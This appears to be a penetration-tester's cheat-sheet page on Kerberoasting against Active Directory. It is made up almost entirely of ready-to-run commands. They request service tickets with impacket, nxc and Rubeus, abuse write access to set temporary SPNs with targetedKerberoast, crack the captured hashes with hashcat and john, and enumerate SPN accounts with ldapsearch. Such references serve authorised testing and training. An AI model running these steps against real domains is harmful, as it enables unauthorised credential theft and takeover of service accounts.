# Kerberoasting

Any valid domain account can request service tickets for accounts with an SPN. The ticket is encrypted with the service account password hash.

## Linux

```bash
impacket-GetUserSPNs '<DOMAIN>/<USERNAME>' \
  -dc-ip <DC_IP> -request -outputfile <KERBEROAST_OUTPUT>
```

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --kerberoasting <KERBEROAST_OUTPUT>
```

## Targeted Kerberoasting

[targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast) works like `impacket-GetUserSPNs` and `nxc` for accounts that already have an SPN, but it also handles users without one. If the current account has write access to `servicePrincipalName` on a target user, the tool sets a temporary SPN, requests the ticket, then removes the SPN.

That write access is the prerequisite. It will not work against arbitrary users without an ACL path.

Install:

```bash
git clone https://github.com/ShutdownRepo/targetedKerberoast
cd targetedKerberoast
pip install -r requirements.txt
```

Run against users where abuse is possible:

```bash
python3 targetedKerberoast.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  --dc-ip <DC_IP> -o <KERBEROAST_OUTPUT>
```

Target one user:

```bash
python3 targetedKerberoast.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  --dc-ip <DC_IP> --request-user <TARGET_USER> -o <KERBEROAST_OUTPUT>
```

Use `-U <USERS_FILE> --only-abuse` to focus on accounts without an existing SPN. The tool also supports pass-the-hash with `-H '<NT_HASH>'`, Kerberos with `-k`, and John output with `-f john`. Verify temporary SPNs were removed during cleanup.

## Windows

```powershell
.\Rubeus.exe kerberoast /outfile:<KERBEROAST_OUTPUT>
```

## Crack

```bash
hashcat -m 13100 <KERBEROAST_OUTPUT> <WORDLIST> -r <RULE_FILE>
john --format=krb5tgs --wordlist=<WORDLIST> <KERBEROAST_OUTPUT>
```

## Enumerate First

```bash
ldapsearch -x -H ldap://<DC_IP> \
  -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(servicePrincipalName=*)' sAMAccountName servicePrincipalName
```

See [LDAP](../services/ldap.md) for more filter examples.
